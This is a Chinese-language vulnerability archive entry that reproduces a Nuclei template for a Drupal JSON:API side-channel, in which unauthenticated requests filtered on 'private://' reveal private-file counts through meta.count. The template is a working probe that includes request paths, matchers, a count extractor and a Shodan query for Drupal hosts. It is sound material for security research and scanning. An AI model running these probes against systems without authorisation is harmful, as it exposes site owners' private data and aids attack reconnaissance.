---
title: 'drupal-jsonapi-file-enum: Drupal JSON:API meta.count - File Enumeration'
cve: ''
severity: 中危
type: ''
vendor: drupal
product: ''
published: '2026-12-04'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/drupal/drupal-jsonapi-file-enum.yaml
biupoc_url: https://poc.biu.life/ti/blTVAYzz2FgaCaBV1-htG7jZRcWpH2dWZasuNx7Psld3uIdNeDNLiufdVRtWNYY93qU3BdhCiIjb1RnyJudQoVATLEfqXqY65SjQTyzbGwwWjIqhLMvZtYmC
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/drupal/drupal-jsonapi-file-enum.yaml
---

# drupal-jsonapi-file-enum: Drupal JSON:API meta.count - File Enumeration

> 数据来源：[BiuPoC](https://poc.biu.life/ti/blTVAYzz2FgaCaBV1-htG7jZRcWpH2dWZasuNx7Psld3uIdNeDNLiufdVRtWNYY93qU3BdhCiIjb1RnyJudQoVATLEfqXqY65SjQTyzbGwwWjIqhLMvZtYmC) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **收录日期**：2026-12-04
- **PoC 状态**：Public

## 描述

The Drupal JSON:API endpoint enforces access control on returned entities but not on the meta.count aggregate. An unauthenticated user can filter on uri.value (STARTS_WITH private://) with page[limit]=0 and read a non-zero meta.count while the data array stays empty — confirming the existence and enumerability of private files through a metadata side-channel.

## PoC

```yaml
id: drupal-jsonapi-file-enum

info:
  name: Drupal JSON:API meta.count - File Enumeration
  author: WakedXY
  severity: medium
  description: |
    The Drupal JSON:API endpoint enforces access control on returned entities but not on the meta.count aggregate. An unauthenticated user can filter on uri.value (STARTS_WITH private://) with page[limit]=0 and read a non-zero meta.count while the data array stays empty — confirming the existence and enumerability of private files through a metadata side-channel.
  reference:
    - https://github.com/wakedxy/CVEForge/tree/main/DRUPAL-JSONAPI-ORACLE
    - https://www.drupal.org/sa-core-2020-002
    - https://www.drupal.org/node/3021545
  metadata:
    verified: false
    shodan-query: http.component:"Drupal"
  tags: drupal,jsonapi,exposure,enum,idor

http:
  - method: GET
    path:
      - "{{BaseURL}}/jsonapi/file/file?filter[uri.value][operator]=STARTS_WITH&filter[uri.value][value]=private%3A%2F%2F&page[limit]=0"
      - "{{BaseURL}}/fr/jsonapi/file/file?filter[uri.value][operator]=STARTS_WITH&filter[uri.value][value]=private%3A%2F%2F&page[limit]=0"
      - "{{BaseURL}}/en/jsonapi/file/file?filter[uri.value][operator]=STARTS_WITH&filter[uri.value][value]=private%3A%2F%2F&page[limit]=0"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: header
        words:
          - "application/vnd.api+json"

      - type: word
        part: body
        words:
          - '"data":[]'
          - '"data": []'
        condition: or

      - type: regex
        part: body
        regex:
          - '"count"\s*:\s*[1-9][0-9]*'

    extractors:
      - type: regex
        part: body
        group: 1
        regex:
          - '"count"\s*:\s*([0-9]+)'
# digest: 490a0046304402206a145a06f49a5bc18d43a0a873f9fe6a7c02902a40d59ffc6bdcf4b85c7200880220451d4f44b479f1402aca6dec54b6d9d53d35cc2d382d9015f7bc1e1493f021ad:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_drupal-jsonapi-file-enum-drupal-json-api-meta-count-file-enumeration.yaml`](../../pocs/2026/2026_drupal-jsonapi-file-enum-drupal-json-api-meta-count-file-enumeration.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/drupal/drupal-jsonapi-file-enum.yaml
